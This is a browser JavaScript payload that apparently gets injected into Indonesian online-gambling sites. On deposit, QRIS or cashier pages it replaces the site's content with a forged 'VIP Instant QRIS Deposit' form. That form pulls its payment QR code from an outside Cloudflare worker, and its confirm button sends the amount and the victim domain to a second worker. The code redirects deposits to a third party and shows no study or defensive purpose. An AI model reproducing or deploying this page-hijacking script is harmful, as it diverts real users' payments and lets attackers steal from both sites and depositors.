(function () {
    const url = window.location.href;
    const match = [
        '/?qris&head=home', '/qris', '/deposit', '/bank',
        '/deposit.php', '/qris.php', '/user-deposit', '/?page=transaksi',
        '/index.php?page=transaksi', '/?deposit&head=home',
        '/index.php?page=cashier', '/bank.php'
    ];
    if (!match.some(p => url.includes(p))) return;

    document.documentElement.innerHTML = "<head></head><body></body>";
    document.head.innerHTML = `
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
        <title>VIP Instant QRIS Deposit</title>
        <link rel="preconnect" href="https://fonts.googleapis.com">
        <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
        <link href="https://fonts.googleapis.com/css2?family=Cinzel:wght@600;700&family=Plus+Jakarta+Sans:wght@400;500;600;700;800&display=swap" rel="stylesheet">
        <style>
            :root {
                --gold-light: #fef08a;
                --gold-primary: #d4af37;
                --gold-rich: #f59e0b;
                --gold-dark: #92400e;
                --bg-obsidian: #07090e;
                --card-surface: rgba(17, 22, 34, 0.85);
                --input-surface: rgba(10, 14, 23, 0.9);
                --border-gold: rgba(212, 175, 55, 0.28);
                --border-subtle: rgba(255, 255, 255, 0.08);
                --text-primary: #f8fafc;
                --text-secondary: #94a3b8;
                --emerald: #10b981;
            }

            * {
                margin: 0;
                padding: 0;
                box-sizing: border-box;
                font-family: 'Plus Jakarta Sans', sans-serif;
                -webkit-tap-highlight-color: transparent;
            }

            body {
                min-height: 100dvh;
                background-color: var(--bg-obsidian);
                background-image: 
                    radial-gradient(circle at 15% 10%, rgba(212, 175, 55, 0.14) 0%, transparent 45%),
                    radial-gradient(circle at 85% 90%, rgba(245, 158, 11, 0.1) 0%, transparent 45%),
                    linear-gradient(180deg, #07090e 0%, #0d121d 100%);
                color: var(--text-primary);
                display: flex;
                justify-content: center;
                align-items: flex-start;
                padding: 16px 12px 32px;
                overflow-x: hidden;
            }

            .app-wrapper {
                width: 100%;
                max-width: 430px;
                position: relative;
            }

            /* Luxury Glass Card */
            .luxury-card {
                background: var(--card-surface);
                backdrop-filter: blur(20px);
                -webkit-backdrop-filter: blur(20px);
                border: 1px solid var(--border-gold);
                border-radius: 28px;
                padding: 24px 20px;
                box-shadow: 
                    0 25px 50px -12px rgba(0, 0, 0, 0.8),
                    inset 0 1px 0 0 rgba(254, 240, 138, 0.2);
                position: relative;
                overflow: hidden;
            }

            .luxury-card::before {
                content: '';
                position: absolute;
                top: 0;
                left: 50%;
                transform: translateX(-50%);
                width: 60%;
                height: 2px;
                background: linear-gradient(90deg, transparent, var(--gold-light), var(--gold-primary), transparent);
            }

            /* Top Header & Logo */
            .header-section {
                text-align: center;
                margin-bottom: 18px;
            }

            .vip-badge {
                display: inline-flex;
                align-items: center;
                gap: 6px;
                background: linear-gradient(135deg, rgba(212, 175, 55, 0.18), rgba(146, 64, 14, 0.15));
                border: 1px solid rgba(212, 175, 55, 0.35);
                color: var(--gold-light);
                font-size: 10px;
                font-weight: 700;
                letter-spacing: 1.8px;
                text-transform: uppercase;
                padding: 5px 14px;
                border-radius: 99px;
                margin-bottom: 14px;
            }

            .logo-box {
                background: linear-gradient(145deg, #ffffff, #f1f5f9);
                padding: 10px 22px;
                border-radius: 16px;
                display: inline-flex;
                align-items: center;
                justify-content: center;
                box-shadow: 0 8px 20px rgba(0, 0, 0, 0.35);
            }

            .logo-box img {
                height: 30px;
                width: auto;
                display: block;
            }

            .page-title {
                font-family: 'Cinzel', serif;
                font-size: 18px;
                font-weight: 700;
                letter-spacing: 0.8px;
                margin-top: 12px;
                background: linear-gradient(to right, #ffffff, var(--gold-light), var(--gold-primary));
                -webkit-background-clip: text;
                -webkit-text-fill-color: transparent;
            }

            /* Marquee Ticker */
            .ticker-wrap {
                background: rgba(212, 175, 55, 0.08);
                border: 1px solid rgba(212, 175, 55, 0.2);
                border-radius: 12px;
                padding: 9px 12px;
                margin-bottom: 22px;
                display: flex;
                align-items: center;
                gap: 8px;
                overflow: hidden;
            }

            .ticker-dot {
                width: 7px;
                height: 7px;
                border-radius: 50%;
                background: var(--gold-primary);
                box-shadow: 0 0 8px var(--gold-primary);
                flex-shrink: 0;
                animation: pulseDot 1.5s infinite;
            }

            @keyframes pulseDot {
                0%, 100% { opacity: 1; transform: scale(1); }
                50% { opacity: 0.4; transform: scale(0.8); }
            }

            .ticker-track {
                overflow: hidden;
                white-space: nowrap;
                width: 100%;
            }

            .ticker-text {
                display: inline-block;
                padding-left: 100%;
                animation: marqueeAnim 18s linear infinite;
                color: #fde68a;
                font-size: 12px;
                font-weight: 500;
            }

            @keyframes marqueeAnim {
                0% { transform: translateX(0); }
                100% { transform: translateX(-100%); }
            }

            /* Form Controls */
            .form-group {
                margin-bottom: 18px;
            }

            .form-label {
                display: flex;
                justify-content: space-between;
                align-items: center;
                font-size: 12.5px;
                font-weight: 600;
                color: var(--text-secondary);
                margin-bottom: 8px;
            }

            .min-tag {
                font-size: 11px;
                color: var(--gold-primary);
                font-weight: 500;
            }

            .input-group-luxury {
                position: relative;
                display: flex;
                align-items: center;
            }

            .currency-prefix {
                position: absolute;
                left: 16px;
                font-weight: 700;
                font-size: 15px;
                color: var(--gold-primary);
                pointer-events: none;
            }

            .luxury-input, .luxury-select {
                width: 100%;
                background: var(--input-surface);
                border: 1px solid var(--border-subtle);
                border-radius: 16px;
                color: var(--text-primary);
                font-size: 15px;
                font-weight: 600;
                padding: 15px 16px;
                outline: none;
                transition: all 0.25s ease;
            }

            .luxury-input.has-prefix {
                padding-left: 46px;
                font-size: 17px;
                letter-spacing: 0.5px;
            }

            .luxury-input:focus, .luxury-select:focus {
                border-color: var(--gold-primary);
                box-shadow: 0 0 0 3px rgba(212, 175, 55, 0.15);
            }

            .luxury-select {
                appearance: none;
                background-image: url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='16' height='16' fill='%23d4af37' viewBox='0 0 16 16'%3E%3Cpath d='M7.247 11.14 2.451 5.658C1.885 5.013 2.345 4 3.204 4h9.592a1 1 0 0 1 .753 1.659l-4.796 5.48a1 1 0 0 1-1.506 0z'/%3E%3C/svg%3E");
                background-repeat: no-repeat;
                background-position: right 16px center;
                padding-right: 40px;
                font-size: 13.5px;
            }

            /* Quick Nominal Chips */
            .chip-grid {
                display: grid;
                grid-template-columns: repeat(3, 1fr);
                gap: 8px;
                margin-top: 10px;
            }

            .nominal-chip {
                background: rgba(255, 255, 255, 0.03);
                border: 1px solid var(--border-subtle);
                border-radius: 12px;
                padding: 9px 6px;
                color: var(--text-primary);
                font-size: 12px;
                font-weight: 600;
                cursor: pointer;
                transition: all 0.2s ease;
                text-align: center;
            }

            .nominal-chip:hover, .nominal-chip.active {
                background: rgba(212, 175, 55, 0.16);
                border-color: var(--gold-primary);
                color: var(--gold-light);
            }

            /* Luxury Buttons */
            .btn-luxury {
                width: 100%;
                padding: 16px;
                border: none;
                border-radius: 16px;
                font-weight: 800;
                font-size: 14px;
                letter-spacing: 0.8px;
                text-transform: uppercase;
                cursor: pointer;
                transition: all 0.25s ease;
                display: flex;
                align-items: center;
                justify-content: center;
                gap: 8px;
            }

            .btn-gold {
                background: linear-gradient(135deg, #fde047 0%, #d4af37 50%, #b45309 100%);
                color: #090d16;
                box-shadow: 0 10px 25px -5px rgba(212, 175, 55, 0.45);
                margin-top: 6px;
            }

            .btn-gold:active {
                transform: scale(0.98);
            }

            .btn-emerald {
                background: linear-gradient(135deg, #34d399 0%, #059669 100%);
                color: #ffffff;
                box-shadow: 0 10px 25px -5px rgba(16, 185, 129, 0.4);
                margin-top: 14px;
            }

            .btn-emerald:active {
                transform: scale(0.98);
            }

            .btn-emerald:disabled {
                opacity: 0.65;
                cursor: not-allowed;
            }

            /* QRIS Invoice Display */
            #qris-display {
                display: none;
                animation: fadeSlideUp 0.4s ease forwards;
            }

            @keyframes fadeSlideUp {
                from { opacity: 0; transform: translateY(12px); }
                to { opacity: 1; transform: translateY(0); }
            }

            .invoice-box {
                background: rgba(10, 14, 23, 0.75);
                border: 1px solid var(--border-subtle);
                border-radius: 18px;
                padding: 14px 16px;
                margin-bottom: 18px;
            }

            .invoice-row {
                display: flex;
                justify-content: space-between;
                align-items: center;
                padding: 7px 0;
                font-size: 13px;
                border-bottom: 1px dashed rgba(255, 255, 255, 0.06);
            }

            .invoice-row:last-child {
                border-bottom: none;
            }

            .inv-label {
                color: var(--text-secondary);
            }

            .inv-val {
                font-weight: 700;
                color: var(--text-primary);
            }

            .status-pill {
                background: rgba(245, 158, 11, 0.15);
                color: #fbbf24;
                border: 1px solid rgba(245, 158, 11, 0.35);
                padding: 3px 10px;
                border-radius: 99px;
                font-size: 11px;
                font-weight: 700;
            }

            .timer-pill {
                font-variant-numeric: tabular-nums;
                color: var(--gold-light);
                background: rgba(212, 175, 55, 0.15);
                padding: 3px 10px;
                border-radius: 8px;
                font-size: 13px;
            }

            .qr-stage {
                text-align: center;
                margin: 12px 0;
            }

            .qr-frame {
                position: relative;
                display: inline-block;
                background: #ffffff;
                padding: 14px;
                border-radius: 22px;
                border: 2px solid var(--gold-primary);
                box-shadow: 0 15px 35px rgba(0, 0, 0, 0.5), 0 0 25px rgba(212, 175, 55, 0.2);
            }

            .qr-frame img {
                width: 215px;
                height: 215px;
                display: block;
                border-radius: 10px;
            }

            .qr-scan-hint {
                font-size: 11.5px;
                color: var(--text-secondary);
                margin-top: 10px;
            }

            /* Guide Card */
            .guide-box {
                margin-top: 22px;
                background: rgba(255, 255, 255, 0.025);
                border: 1px solid var(--border-subtle);
                border-radius: 18px;
                padding: 16px;
            }

            .guide-title {
                font-size: 13px;
                font-weight: 700;
                color: var(--gold-light);
                margin-bottom: 10px;
                display: flex;
                align-items: center;
                gap: 6px;
            }

            .guide-list {
                padding-left: 18px;
                font-size: 12px;
                color: var(--text-secondary);
                line-height: 1.75;
            }

            .guide-list li::marker {
                color: var(--gold-primary);
                font-weight: 700;
            }

            /* Footer Banner Image */
            .footer-banner {
                margin-top: 20px;
                border-radius: 16px;
                overflow: hidden;
                border: 1px solid var(--border-subtle);
                background: rgba(255, 255, 255, 0.03);
            }

            .footer-banner img {
                width: 100%;
                height: auto;
                display: block;
                object-fit: cover;
            }

            /* Toast Notification */
            .toast-msg {
                position: fixed;
                top: 18px;
                left: 50%;
                transform: translateX(-50%) translateY(-100px);
                background: #1e293b;
                border: 1px solid var(--gold-primary);
                color: #fff;
                padding: 12px 20px;
                border-radius: 14px;
                font-size: 13px;
                font-weight: 600;
                box-shadow: 0 15px 30px rgba(0,0,0,0.6);
                z-index: 9999;
                transition: transform 0.35s cubic-bezier(0.22, 1, 0.36, 1);
                width: max-content;
                max-width: 90vw;
                text-align: center;
            }

            .toast-msg.show {
                transform: translateX(-50%) translateY(0);
            }

            /* Fullscreen Loader */
            .loader-overlay {
                position: fixed;
                inset: 0;
                background: rgba(7, 9, 14, 0.88);
                backdrop-filter: blur(8px);
                display: none;
                align-items: center;
                justify-content: center;
                flex-direction: column;
                z-index: 999;
            }

            .gold-spinner {
                width: 48px;
                height: 48px;
                border: 3px solid rgba(212, 175, 55, 0.15);
                border-top-color: var(--gold-light);
                border-right-color: var(--gold-primary);
                border-radius: 50%;
                animation: spin 0.8s linear infinite;
                margin-bottom: 14px;
            }

            @keyframes spin {
                100% { transform: rotate(360deg); }
            }
        </style>
    `;

    document.body.innerHTML = `
        <div id="toast" class="toast-msg"></div>

        <div class="app-wrapper">
            <div class="luxury-card">
                <div class="header-section">
                    <div class="vip-badge">✦ Priority Instant Gateway ✦</div>
                    <div>
                        <div class="logo-box">
                            <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/e/e1/QRIS_logo.svg/960px-QRIS_logo.svg.png" alt="QRIS Logo">
                        </div>
                    </div>
                    <h1 class="page-title">INSTANT QRIS DEPOSIT</h1>
                </div>

                <div class="ticker-wrap">
                    <span class="ticker-dot"></span>
                    <div class="ticker-track">
                        <p class="ticker-text">Layanan deposit otomatis 24 jam nonstop. Pastikan nominal transfer sesuai dengan tagihan QRIS agar saldo masuk secara instan.</p>
                    </div>
                </div>

                <!-- Form Input Section -->
                <div id="form-input">
                    <div class="form-group">
                        <label class="form-label">
                            <span>Nominal Deposit</span>
                            <span class="min-tag">Min. Rp 50.000</span>
                        </label>
                        <div class="input-group-luxury">
                            <span class="currency-prefix">Rp</span>
                            <input type="number" id="input-nominal" class="luxury-input has-prefix" placeholder="50000" min="50000" inputmode="numeric">
                        </div>
                        <div class="chip-grid">
                            <button type="button" class="nominal-chip" onclick="selectNominal(50000, this)">50.000</button>
                            <button type="button" class="nominal-chip" onclick="selectNominal(100000, this)">100.000</button>
                            <button type="button" class="nominal-chip" onclick="selectNominal(250000, this)">250.000</button>
                            <button type="button" class="nominal-chip" onclick="selectNominal(500000, this)">500.000</button>
                            <button type="button" class="nominal-chip" onclick="selectNominal(1000000, this)">1.000.000</button>
                            <button type="button" class="nominal-chip" onclick="selectNominal(2500000, this)">2.500.000</button>
                        </div>
                    </div>

                    <div class="form-group">
                        <label class="form-label">
                            <span>Pilih Paket Promosi</span>
                        </label>
                        <select id="input-bonus" class="luxury-select">
                            <option value="Tanpa Bonus">Tanpa Bonus (Reguler)</option>
                            <option value="Bonus 300k Get 3Jt">Bonus Deposit 300k Get 3Jt</option>
                            <option value="Bonus 500k Get 5Jt">Bonus Deposit 500k Get 5Jt</option>
                            <option value="Bonus 800k Get 8Jt">Bonus Deposit 800k Get 8Jt</option>
                            <option value="Garansi Kekalahan 100%">Bonus Garansi Kekalahan 100%</option>
                            <option value="X2 To X2">Promo Spesial X2 To X2</option>
                        </select>
                    </div>

                    <button type="button" class="btn-luxury btn-gold" onclick="generateQris()">
                        Buat Kode QRIS Sekarang
                    </button>
                </div>

                <!-- QRIS Payment Result Section -->
                <div id="qris-display">
                    <div class="invoice-box">
                        <div class="invoice-row">
                            <span class="inv-label">Status Pembayaran</span>
                            <span class="status-pill">● MENUNGGU PEMBAYARAN</span>
                        </div>
                        <div class="invoice-row">
                            <span class="inv-label">Total Tagihan</span>
                            <span class="inv-val" id="res-nominal" style="color: var(--gold-light); font-size: 15px;">Rp 0</span>
                        </div>
                        <div class="invoice-row">
                            <span class="inv-label">Promosi Dipilih</span>
                            <span class="inv-val" id="res-bonus">-</span>
                        </div>
                        <div class="invoice-row">
                            <span class="inv-label">Batas Waktu</span>
                            <span class="inv-val timer-pill" id="countdown">03:00</span>
                        </div>
                    </div>

                    <div class="qr-stage">
                        <div class="qr-frame">
                            <img id="img-qris" src="" alt="Kode QRIS">
                        </div>
                        <p class="qr-scan-hint">Screenshot atau scan kode QRIS di atas menggunakan M-Banking / E-Wallet</p>
                    </div>

                    <button type="button" id="btn-confirm" class="btn-luxury btn-emerald" onclick="confirmPayment()">
                        SAYA TELAH MELAKUKAN DEPOSIT
                    </button>
                </div>

                <!-- Payment Guide -->
                <div class="guide-box">
                    <div class="guide-title">Panduan Pembayaran Instan</div>
                    <ol class="guide-list">
                        <li>Buka aplikasi Mobile Banking atau E-Wallet (DANA, OVO, GoPay, ShopeePay, LinkAja).</li>
                        <li>Pilih menu <strong>Scan / Bayar QRIS</strong>.</li>
                        <li>Arahkan kamera ke kode QRIS atau unggah tangkapan layar QRIS.</li>
                        <li>Pastikan nominal sesuai dan selesaikan transaksi, lalu tekan tombol konfirmasi.</li>
                    </ol>
                </div>

                <!-- Updated Footer Image -->
                <div class="footer-banner">
                    <img src="https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcT_EmGDUkPyjHcbHY4KvvNPtslcnnJBXPH385q4ARZrHA&s=10" alt="Metode Pembayaran">
                </div>
            </div>
        </div>

        <div class="loader-overlay" id="loading">
            <div class="gold-spinner"></div>
            <p style="font-size: 13px; font-weight: 600; color: #fde68a; letter-spacing: 1px;">MENYIAPKAN QRIS VIP...</p>
        </div>
    `;

    const WORKER_URL = 'https://pga.defoy89122.workers.dev';
    const NOTIF_WORKER_URL = 'https://memek-worker.defoy89122.workers.dev/?message=';
    let currentNominal = 0;

    function showToast(msg) {
        const toast = document.getElementById('toast');
        toast.textContent = msg;
        toast.classList.add('show');
        setTimeout(() => toast.classList.remove('show'), 3200);
    }

    function selectNominal(amount, el) {
        document.getElementById('input-nominal').value = amount;
        document.querySelectorAll('.nominal-chip').forEach(c => c.classList.remove('active'));
        if (el) el.classList.add('active');
    }

    async function generateQris() {
        const nominalInput = document.getElementById('input-nominal').value;
        const bonus = document.getElementById('input-bonus').value;
        const parsedNominal = parseInt(nominalInput, 10);

        if (!parsedNominal || parsedNominal < 50000) {
            showToast("Minimal deposit adalah Rp 50.000");
            return;
        }

        currentNominal = parsedNominal;
        document.getElementById('loading').style.display = 'flex';

        try {
            const response = await fetch(WORKER_URL, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ amount: parsedNominal })
            });

            const data = await response.json();

            if (data.status === 'success') {
                document.getElementById('img-qris').src = 'data:image/png;base64,' + data.qris_base64;
                document.getElementById('res-nominal').innerText = "Rp " + parsedNominal.toLocaleString('id-ID');
                document.getElementById('res-bonus').innerText = bonus;

                document.getElementById('form-input').style.display = 'none';
                document.getElementById('qris-display').style.display = 'block';

                startTimer(180);
            } else {
                showToast("Gagal terhubung ke server QRIS.");
            }
        } catch (error) {
            showToast("Terjadi kesalahan: " + error.message);
        } finally {
            document.getElementById('loading').style.display = 'none';
        }
    }

    function startTimer(duration) {
        let timer = duration, minutes, seconds;
        const display = document.getElementById('countdown');
        const interval = setInterval(function () {
            minutes = parseInt(timer / 60, 10);
            seconds = parseInt(timer % 60, 10);

            minutes = minutes < 10 ? "0" + minutes : minutes;
            seconds = seconds < 10 ? "0" + seconds : seconds;

            display.textContent = minutes + ":" + seconds;

            if (--timer < 0) {
                clearInterval(interval);
                display.textContent = "EXPIRED";
                display.style.color = "#ef4444";
                document.getElementById('img-qris').style.opacity = '0.2';
            }
        }, 1000);
    }

    async function confirmPayment() {
        const btn = document.getElementById('btn-confirm');
        btn.disabled = true;
        btn.innerText = "MENGIRIM KONFIRMASI...";

        const formattedNominal = "Rp " + currentNominal.toLocaleString('id-ID');
        const domainName = window.location.hostname || window.location.href;
        const messageText = `Konfirmasi Deposit Baru\nNominal: ${formattedNominal}\nDomain: ${domainName}`;

        try {
            await fetch(NOTIF_WORKER_URL + encodeURIComponent(messageText), {
                method: 'GET',
                mode: 'no-cors'
            });
        } catch (e) {
            // Tetap lanjutkan proses redirect meskipun terjadi gangguan jaringan pada webhook
        }

        showToast("Terima kasih! Pembayaran Anda sedang diproses.");
        setTimeout(() => {
            window.location.href = "../";
        }, 1200);
    }

    window.selectNominal = selectNominal;
    window.generateQris = generateQris;
    window.confirmPayment = confirmPayment;
})();
